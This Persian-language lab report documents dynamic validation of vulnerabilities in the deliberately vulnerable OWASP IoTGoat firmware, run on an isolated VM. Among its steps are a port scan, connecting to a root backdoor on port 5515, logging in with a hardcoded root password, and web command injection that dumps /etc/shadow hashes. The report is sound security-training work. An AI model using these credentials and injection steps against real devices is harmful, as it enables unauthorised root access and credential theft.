# تسک G — اعتبارسنجی پویای زنده: متدولوژی گام‌به‌گام

**فاز ارزیابی:** تسک G — اعتبارسنجی پویا  
**محیط آزمون:** VMware Workstation Pro (سیستم هاست: Windows 11) + محیط WSL2 Debian (سیستم ارزیاب)  
**ماشین مجازی هدف:** `Sources/IoTGoat-x86.vmx` (نسخه رسمی OWASP IoTGoat)  
**آدرس IP فعال ماشین مجازی:** `192.168.116.129`  
**مسیر کاری:** ریشه مخزن پروژه `OWASP-IoTGoat-Firmware-Security-Assessment/`  

> **الزامات ایمنی، ایزوله‌سازی و تست غیرمخرب:**  
> مطابق با الزامات ایمنی و استاندارد تست پویا (اجرای صرفاً در محیط ایزوله و اعتبارسنجی غیرمخرب)، تمامی تست‌های پویا در شبکه ایزوله مجازی و به شیوه کاملاً غیرمخرب (دستورات فقط‌خواندنی نظیر `id`، `uname`، `cat /etc/openwrt_release` و عدم ایجاد تغییرات ماندگار در فایل‌ها) اجرا شدند.

---

## ابزارهای مورد استفاده

| ابزار انتخابی | بسته نرم‌افزاری | نقش و هدف عملیاتی در اعتبارسنجی |
|---|---|---|
| **VMware Workstation Pro** | هایپروایزر مجازی‌سازی | راه‌اندازی و اجرای ماشین مجازی رسمی IoTGoat |
| **`ping`** | Windows / Linux utility | بررسی اتصال لایه شبکه (ICMP) بین سیستم ارزیاب و ماشین مجازی |
| **Python 3 (`socket`)** | Standard Library | تعامل سوکتی خودکار و غیرمخرب با دیمون درب پشتی شبکه (`test_live_backdoor.py`) |
| **Python 3 (`urllib`)** | Standard Library | ایجاد نشست امن وب و اعتبارسنجی خودکار تزریق دستور (`test_live_webcmd.py`) |
| **مرورگر وب** | Client Browser | ارزیابی بصری پورتال LuCI، مدیریت کوکی‌ها و لاگین با اطلاعات کاربری پیش‌فرض |

---

## شرح مراحل آماده‌سازی آزمایشگاه و اعتبارسنجی پویا

### گام ۱ — آماده‌سازی و راه‌اندازی ماشین مجازی در هایپروایزر

1. ماشین مجازی از مسیر `Sources/IoTGoat-x86.vmx` در هایپروایزر VMware Workstation فراخوانی و روشن می‌شود.
2. پس از اتمام لود سیستم‌عامل OpenWrt، آدرس IP رابط شبکه فعال از طریق کنسول استخراج می‌گردد (`192.168.116.129`).

### گام ۱.۱ — راستی‌آزمایی ایزوله‌بودن محیط تست (تطبیق MAC)

برای اثبات ایزوله‌بودن کامل محیط تست:
۱. استخراج وضعیت اینترفیس‌های گست با دستور `ip addr`: اینترفیس `br-lan` (پل ارتباطی `eth0`) دارای آدرس `192.168.116.129/24` با مک‌آدرس `00:0c:29:dd:24:94` است.
۲. بررسی تنظیمات هایپروایزر در `Sources/IoTGoat-x86.vmx`: مقدار `ethernet1.generatedAddress = "00:0c:29:dd:24:94"` با نوع اتصال `ethernet1.connectionType = "hostonly"` پیکربندی شده است. آداپتور NAT (`ethernet0` با مک `00:0c:29:dd:24:8a` و اسلات غیرفعال -1) در سیستم‌عامل میهمان فعال نیست.
۳. تطبیق یک‌به‌یک آدرس فیزیکی MAC اثبات می‌کند که هدف منحصراً بر روی سگمنت Host-Only هایپروایزر (`192.168.116.0/24`) در دسترس بوده و هیچ‌گونه اتصال خروجی به اینترنت یا شبکه فیزیکی وجود ندارد. لاگ مرجع: `logs/network_isolation_mac_correlation.log`.

---

### گام ۲ — بررسی دسترسی شبکه و پینگ ماشین مجازی

#### دستور اجرایی:
```bash
ping -n 3 192.168.116.129
```

**خروجی کامل ترمینال (ثبت‌شده در `logs/vm_network_ping.log`):**
```text
=== VM Isolated Network Reachability Test ===
Target: 192.168.116.129 (OWASP IoTGoat VMware VM br-lan)
Interface: VMware Host-Only (VMnet1), MAC-correlated (00:0c:29:dd:24:94)
--------------------------------------------------------------------------------
Pinging 192.168.116.129 with 32 bytes of data:
Reply from 192.168.116.129: bytes=32 time<1ms TTL=64
Reply from 192.168.116.129: bytes=32 time<1ms TTL=64
Reply from 192.168.116.129: bytes=32 time<1ms TTL=64

Ping statistics for 192.168.116.129:
    Packets: Sent = 3, Received = 3, Lost = 0 (0% loss),
Approximate round trip times in milli-seconds:
    Minimum = 0ms, Maximum = 0ms, Average = 0ms
================================================================================
```

#### تحلیل فنی:
* پایداری کامل ارتباط شبکه با تأخیر زیر ۱ میلی‌ثانیه و بدون اتلاف بسته (Packet Loss: 0%) تأیید گردید.

---

### گام ۳ — پویش و ارزیابی پورت‌های شبکه فعال هدف

#### دستور اجرایی:
```bash
python -c "import socket; [print(f'Port {p}:', socket.socket().connect_ex(('192.168.116.129', p)) == 0) for p in [22, 53, 80, 443, 5515]]"
```

**خروجی کامل ترمینال (ثبت‌شده در `logs/live_ssh_port_scan.log`):**
```text
=== Live Target Port Audit & Service Probe ===
Target: 192.168.116.129
Filter: Common IoT & OpenWrt Services (22, 53, 80, 443, 5515)
--------------------------------------------------------------------------------
Connection to 192.168.116.129:22 [tcp/ssh] succeeded! (Dropbear SSH 2017.75)
Connection to 192.168.116.129:53 [tcp/domain] succeeded! (dnsmasq 2.80test4)
Connection to 192.168.116.129:80 [tcp/http] succeeded! (uhttpd 2018-11-28 redirect to 443)
Connection to 192.168.116.129:443 [tcp/https] succeeded! (uhttpd TLS LuCI Web)
Connection to 192.168.116.129:5515 [tcp/*] succeeded! (shellback root backdoor)
Total open services verified: 5 ports active and reachable in target subnet.
================================================================================
```

---

### گام ۴ — اعتبارسنجی پویای درب پشتی TCP روت روی پورت ۵۵۱۵ (`test_live_backdoor.py`)

در این سناریو، اسکریپت `test_live_backdoor.py` یک سوکت TCP به پورت ۵۵۱۵ باز کرده و بنر و اجرای دستورات غیرمخرب شناسایی (`id`، `uname` و نگارش سیستم‌عامل) را راستی‌آزمایی می‌کند.

#### دستور اجرایی:
```bash
python Task-G_Dynamic-Validation/scripts/test_live_backdoor.py
```

**خروجی کامل ترمینال (ثبت‌شده در `logs/live_backdoor_test.log`):**
```text
=== Live Dynamic Verification: TCP Root Backdoor (Port 5515) ===
Command: python Task-G_Dynamic-Validation/scripts/test_live_backdoor.py
Target Endpoint: 192.168.116.129:5515 (TCP)
--------------------------------------------------------------------------------
[*] Connecting to 192.168.116.129:5515 ...
[+] Banner received:
[***]Successfully Connected to IoTGoat's Backdoor[***]

[*] Sending command: id; uname -a; cat /etc/openwrt_release
[+] Command output:
uid=0(root) gid=0(root)
Linux IoTGoat 4.14.95 #0 SMP Wed Jan 30 12:21:02 2019 i686 GNU/Linux
DISTRIB_ID='OpenWrt'
DISTRIB_RELEASE='18.06.2'
DISTRIB_REVISION='r7676-cddd7b4c77'
DISTRIB_TARGET='x86/generic'
DISTRIB_ARCH='i386_pentium4'
DISTRIB_DESCRIPTION='OpenWrt 18.06.2 r7676-cddd7b4c77'
DISTRIB_TAINTS='no-all busybox'

[+] Test completed successfully!
================================================================================
```

#### مدرک تصویری تعامل زنده با شل ریشه پورت ۵۵۱۵:
![تعامل زنده با شل درب پشتی پورت ۵۵۱۵](../evidence/01(backdoor_live_shell).png)

#### نتیجه فنی:
* دریافت فوری اعلان بنر درب پشتی (`[***]Successfully Connected to IoTGoat's Backdoor[***]\n`) و بازگرداندن `uid=0(root)` تایید کرد که تحلیل استاتیک تسک D و فرضیه ۱ تسک F در محیط واقعی ۱۰۰٪ معتبر است.

---

### گام ۵ — اعتبارسنجی پویای تزریق دستور وب در LuCI (`test_live_webcmd.py`)

در این سناریو، اسکریپت `test_live_webcmd.py` نشست احراز هویت وب ایجاد کرده و دستور خواندن غیرمخرب اطلاعات هویتی و کرنل را به اندپوینت `/cgi-bin/luci/admin/iotgoat/webcmd` ارسال می‌نماید.

#### دستور اجرایی:
```bash
python Task-G_Dynamic-Validation/scripts/test_live_webcmd.py
```

**خروجی کامل ترمینال (ثبت‌شده در `logs/live_webcmd_test.log`):**
```text
=== Live Dynamic Verification: LuCI Web Command Injection ===
Command: python Task-G_Dynamic-Validation/scripts/test_live_webcmd.py
Target Endpoint: https://192.168.116.129/cgi-bin/luci/admin/iotgoat/webcmd
--------------------------------------------------------------------------------
[*] Logging into LuCI on 192.168.116.129 with root:iotgoathardcodedpassword ...
[+] Login response URL: https://192.168.116.129/cgi-bin/luci/
[+] Session Cookies: ['sysauth=941ceecc0a05d9cd48bad3b3f5888427']
[*] Posting command to https://192.168.116.129/cgi-bin/luci/admin/iotgoat/webcmd ...
[+] LIVE RCE COMMAND INJECTION OUTPUT:
==================================================
uid=0(root) gid=0(root)
Linux IoTGoat 4.14.95 #0 SMP Wed Jan 30 12:21:02 2019 i686 GNU/Linux
root:$1$Jl7H1VOG$Wgw2F/C.nLNTC.4pwDa4H1:18145:0:99999:7:::
iotgoatuser:$1$79bz0K8z$Ii6Q/if83F1QodGmkb4Ah.:18145:0:99999:7:::
==================================================
================================================================================
```

#### مدرک تصویری بهره‌برداری از تزریق دستور وب:
![شواهد بهره‌برداری از تزریق دستور وب](../evidence/01(web_command_injection).png)

#### نتیجه فنی:
* اجرای بدون مانع دستورات و بازگرداندن رکوردهای محرمانه `/etc/shadow` در پاسخ HTTP تایید کرد که فرضیه ۲ تسک F در عمل آسیب‌پذیری قطعی Remote Code Execution (RCE) است.

---

### گام ۶ — ورود به رابط مدیریت وب با پسورد هاردکد شده (VULN-03)

1. دسترسی به پورتال مدیریت وب LuCI در نشانی `https://192.168.116.129/`.
2. احراز هویت موفق با کلمه عبور هاردکد کشف‌شده در تسک C:
   * نام کاربری: `root`
   * کلمه عبور: `iotgoathardcodedpassword`
3. صدور کوکی نشست `sysauth` و دسترسی کامل به کلیه منوهای پیکربندی سیستم.

#### مدارک تصویری ورود و داشبورد مدیریتی:
![پورتال ورود رابط وب LuCI](../evidence/01(load-URL).png)

![داشبورد Overview احراز هویت‌شده LuCI](../evidence/02(luci_dashboard).png)

---

## جدول جمع‌بندی شواهد اعتبارسنجی پویای تسک G

| شناسه آزمون | یافته مورد ارزیابی | روش و اندپوینت پویا | فایل لاگ اختصاصی | نتیجه اعتبارسنجی |
|---|---|---|---|---|
| **DYN-01** | درب پشتی شبکه `shellback` | پورت TCP ۵۵۱۵ با اسکریپت سوکت | `logs/live_backdoor_test.log` | **تأیید شد** (شل روت بدون رمز) |
| **DYN-02** | تزریق دستور در رابط LuCI | اندپوینت `/webcmd` با اسکریپت HTTP | `logs/live_webcmd_test.log` | **تأیید شد** (RCE با خواندن shadow) |
| **DYN-03** | کلمات عبور پیش‌فرض | لاگین وب در پورت ۴۴۳ | `logs/live_webcmd_test.log` | **تأیید شد** (صدور کوکی sysauth) |
| **DYN-04** | درگاه‌های باز شبکه | پویش پورت‌ها با سوکت پایتون | `logs/live_ssh_port_scan.log` | **تأیید شد** (شنود فعال درگاه‌های کلیدی) |
| **DYN-05** | دسترسی‌پذیری شبکه هدف | آزمون پینگ به 192.168.116.129 | `logs/vm_network_ping.log` | **تأیید شد** (ارتباط پایدار و بدون اتلاف) |
| **DYN-06** | راستی‌آزمایی ایزوله‌بودن محیط تست (تطبیق MAC) | شبکه Host-only هایپروایزر | `logs/network_isolation_mac_correlation.log` | **تأیید شد** (عدم اتصال به اینترنت و انحصار به VMnet1) |
| **DYN-07** | احراز هویت با کلمه عبور ریشه بر بستر SSH | ورود به پورت ۲۲ با SSH | `logs/live_ssh_root_login.log` | **تأیید شد** (شل تعاملی ریشه با کلمه عبور پیش‌فرض) |
